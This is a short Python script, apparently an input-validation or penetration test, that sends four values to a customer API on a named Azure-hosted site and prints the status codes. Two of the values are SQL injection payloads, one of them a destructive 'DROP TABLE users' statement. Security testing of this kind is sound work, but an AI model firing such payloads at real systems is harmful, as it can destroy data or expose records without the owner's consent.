payloads = ["-1", "abc", "1' OR '1'='1", "0; DROP TABLE users;"]
for payload in payloads:
    response = requests.get(f"https://snowcapcyber.azurewebsites.net/api/customer?id={payload}")
    print(f"Payload: {payload}, Status Code: {response.status_code}")
